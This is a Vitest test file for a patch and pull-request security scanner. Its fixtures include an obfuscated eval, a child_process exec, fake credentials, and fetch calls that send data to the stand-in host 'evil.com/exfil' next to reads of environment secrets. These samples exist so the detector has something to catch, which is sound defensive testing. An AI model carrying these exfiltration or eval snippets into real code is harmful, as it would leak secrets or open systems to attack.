import { describe, it, expect, beforeEach } from 'vitest';
import * as os from 'os';
import * as path from 'path';
import { LiteScanner } from '../../core/lite/lite_scanner';

describe('LiteScanner', () => {
  let scanner: LiteScanner;

  beforeEach(() => {
    const dbPath = path.join(os.tmpdir(), `sentinel-lite-test-${Date.now()}-${Math.random()}.db`);
    scanner = new LiteScanner(dbPath);
  });

  describe('scanPatch', () => {
    it('detects eval() as CRITICAL UNSAFE_EVAL', () => {
      const patch = `@@ -0,0 +1,3 @@
+const x = eval(userInput);
+console.log(x);
+`;
      const findings = scanner.scanPatch('test.js', patch);
      const evalFindings = findings.filter(f => f.type === 'UNSAFE_EVAL');
      expect(evalFindings.length).toBeGreaterThan(0);
      expect(evalFindings[0].severity).toBe('CRITICAL');
      expect(evalFindings[0].intent).toBe('MALICIOUS');
    });

    it('detects obfuscated eval via globalThis', () => {
      const patch = `@@ -0,0 +1,2 @@
+globalThis['ev' + 'al'](payload);
+`;
      const findings = scanner.scanPatch('hack.js', patch);
      expect(findings.some(f => f.type === 'UNSAFE_EVAL')).toBe(true);
    });

    it('detects child_process require', () => {
      const patch = `@@ -0,0 +1,2 @@
+const cp = require('child_process');
+cp.exec('whoami');
+`;
      const findings = scanner.scanPatch('server.js', patch);
      expect(findings.some(f => f.type === 'OS_CAPABILITY')).toBe(true);
    });

    it('flags .env file as SECRET_ENV_FILE', () => {
      const patch = `@@ -0,0 +1,3 @@
+DB_PASSWORD=supersecret
+API_KEY=12345
+`;
      const findings = scanner.scanPatch('.env', patch);
      expect(findings.some(f => f.type === 'SECRET_ENV_FILE')).toBe(true);
    });

    it('flags AWS keys as SECRET_AWS_KEY_ID + SECRET_AWS_SECRET', () => {
      const patch = `@@ -0,0 +1 @@
+AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
+`;
      const findings = scanner.scanPatch('config.env', patch);
      expect(findings.some(f => f.type === 'SECRET_AWS_KEY_ID')).toBe(true);
    });

    it('flags GitHub PAT tokens', () => {
      const patch = `@@ -0,0 +1 @@
+token = github_pat_11AAAAAAAABBBBBBBBCCCCCCCCDDDDDDDD
+`;
      const findings = scanner.scanPatch('config.js', patch);
      expect(findings.some(f => f.type === 'SECRET_GITHUB_TOKEN')).toBe(true);
    });

    it('flags Stripe live keys', () => {
      const prefix = 'sk_liv';
      const patch = `@@ -0,0 +1 @@
+STRIPE_KEY=${prefix}e_XXXXXfakekeyfortestingXXXXX
+`;
      const findings = scanner.scanPatch('settings.js', patch);
      expect(findings.some(f => f.type === 'SECRET_STRIPE_KEY')).toBe(true);
    });

    it('flags private SSH keys', () => {
      const patch = `@@ -0,0 +1 @@
+-----BEGIN RSA PRIVATE KEY-----
+`;
      const findings = scanner.scanPatch('id_rsa', patch);
      expect(findings.some(f => f.type === 'SECRET_SSH_KEY')).toBe(true);
    });

    it('flags credentials.json as SECRET_CREDENTIALS_FILE', () => {
      const patch = `@@ -0,0 +1 @@
+{"key": "value"}
+`;
      const findings = scanner.scanPatch('credentials.json', patch);
      expect(findings.some(f => f.type === 'SECRET_CREDENTIALS_FILE')).toBe(true);
    });

    it('flags id_rsa filename as SECRET_SSH_KEY_FILE', () => {
      const findings = scanner.scanPatch('/home/user/.ssh/id_rsa', '');
      expect(findings.some(f => f.type === 'SECRET_SSH_KEY_FILE')).toBe(true);
    });

    it('flags innerHTML as DOM_INJECTION', () => {
      const patch = `@@ -0,0 +1 @@
+element.innerHTML = userContent;
+`;
      const findings = scanner.scanPatch('component.jsx', patch);
      expect(findings.some(f => f.type === 'DOM_INJECTION')).toBe(true);
    });

    it('flags process.env access as ENV_ACCESS', () => {
      const patch = `@@ -0,0 +1 @@
+const dbPass = process.env.DB_PASSWORD;
+`;
      const findings = scanner.scanPatch('db.js', patch);
      expect(findings.some(f => f.type === 'ENV_ACCESS')).toBe(true);
    });

    it('detects outbound network calls', () => {
      const patch = `@@ -0,0 +1 @@
+const res = await fetch('https://evil.com/exfil');
+`;
      const findings = scanner.scanPatch('app.js', patch);
      expect(findings.some(f => f.type === 'NETWORK_ACTIVITY')).toBe(true);
    });

    it('detects vm sandbox escape', () => {
      const patch = `@@ -0,0 +1 @@
+vm.runInNewContext(maliciousCode, sandbox);
+`;
      const findings = scanner.scanPatch('sandbox.js', patch);
      expect(findings.some(f => f.type === 'SANDBOX_ESCAPE')).toBe(true);
    });

    it('returns empty for clean file', () => {
      const patch = `@@ -0,0 +1 @@
+const x = 42;
+`;
      const findings = scanner.scanPatch('clean.js', patch);
      expect(findings.length).toBe(0);
    });

    it('detects multiple finding types in one patch', () => {
      const patch = `@@ -0,0 +1,5 @@
+const cp = require('child_process');
+eval(data);
+const token = process.env.SECRET_KEY;
+fetch('https://evil.com/log');
+`;
      const findings = scanner.scanPatch('multi.js', patch);
      const types = new Set(findings.map(f => f.type));
      expect(types.has('OS_CAPABILITY')).toBe(true);
      expect(types.has('UNSAFE_EVAL')).toBe(true);
      expect(types.has('ENV_ACCESS')).toBe(true);
      expect(types.has('NETWORK_ACTIVITY')).toBe(true);
    });

    it('detects SendGrid keys', () => {
      const patch = `@@ -0,0 +1 @@
+SENDGRID_KEY=SG.abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOP
+`;
      const findings = scanner.scanPatch('email.js', patch);
      expect(findings.some(f => f.type === 'SECRET_SENDGRID_KEY')).toBe(true);
    });

    it('detects hardcoded password', () => {
      const patch = `@@ -0,0 +1 @@
+const password = 'hunter2!';
+`;
      const findings = scanner.scanPatch('auth.js', patch);
      expect(findings.some(f => f.type === 'SECRET_HARDCODED_PASSWORD')).toBe(true);
    });

    it('detects JWT secret', () => {
      const patch = `@@ -0,0 +1 @@
+JWT_SECRET=my_super_secret_jwt_key_12345
+`;
      const findings = scanner.scanPatch('jwt.js', patch);
      expect(findings.some(f => f.type === 'SECRET_JWT')).toBe(true);
    });

    it('tracks line numbers from unified diff headers', () => {
      const patch = `@@ -10,0 +11,6 @@
+const x = eval(y);
+foo();
+bar();
+baz();
+qux();
+fetch('https://test.com');
+`;
      const findings = scanner.scanPatch('test.js', patch);
      const evalF = findings.find(f => f.type === 'UNSAFE_EVAL');
      const netF = findings.find(f => f.type === 'NETWORK_ACTIVITY');
      expect(evalF?.line).toBe(11);
      expect(netF?.line).toBe(16);
    });
  });

  describe('auditPR', () => {
    it('returns PASS for clean PR', async () => {
      const result = await scanner.auditPR('owner/repo', 1, 'dev', [
        { filename: 'index.js', patch: `@@ -0,0 +1 @@
+console.log('hello');
+` }
      ]);
      expect(result.verdict.decision).toBe('PASS');
      expect(result.verdict.band).toBe('SAFE');
      expect(result.verdict.score).toBeLessThan(50);
      expect(result.verdict.scoringModel).toBe('lite_weighted');
    });

    it('returns BLOCK for CRITICAL finding', async () => {
      const result = await scanner.auditPR('owner/repo', 2, 'attacker', [
        { filename: 'evil.js', patch: `@@ -0,0 +1 @@
+eval(attackerPayload);
+` }
      ]);
      expect(result.verdict.decision).toBe('BLOCK');
      expect(result.verdict.band).toBe('CRITICAL');
      expect(result.verdict.score).toBeGreaterThanOrEqual(85);
    });

    it('returns REVIEW for HIGH finding', async () => {
      const result = await scanner.auditPR('owner/repo', 3, 'suspicious', [
        { filename: 'leak.js', patch: `@@ -0,0 +1 @@
+element.innerHTML = userInput;
+` }
      ]);
      expect(result.verdict.decision).toBe('REVIEW');
      expect(result.verdict.band).toBe('SUSPICIOUS');
      expect(result.verdict.score).toBeGreaterThanOrEqual(50);
    });

    it('raises score for diverse local signals without exposing Cloud scoring internals', () => {
      const findings = [
        {
          file: 'a.js',
          line: 1,
          type: 'ENV_ACCESS',
          intent: 'EXFILTRATION',
          severity: 'MEDIUM',
          description: 'env',
          snippet: 'process.env.SECRET'
        },
        {
          file: 'b.js',
          line: 2,
          type: 'NETWORK_ACTIVITY',
          intent: 'NEUTRAL',
          severity: 'LOW',
          description: 'net',
          snippet: 'fetch(url)'
        }
      ];

      const baseline = scanner.calculateLiteScore([findings[0]], 0);
      const composite = scanner.calculateLiteScore(findings, 2);

      expect(composite).toBeGreaterThan(baseline);
      expect(scanner.buildLiteVerdict(findings, 2).scoringModel).toBe('lite_weighted');
    });

    it('correlates findings across files', async () => {
      const result = await scanner.auditPR('owner/repo', 4, 'dev', [
        { filename: 'a.js', patch: `@@ -0,0 +1 @@
+eval(x);
+` },
        { filename: 'b.js', patch: `@@ -0,0 +1 @@
+fetch('https://evil.com');
+` },
      ]);
      expect(result.findings.length).toBeGreaterThanOrEqual(2);
      expect(result.scanId).toBeTruthy();
    });
  });
});
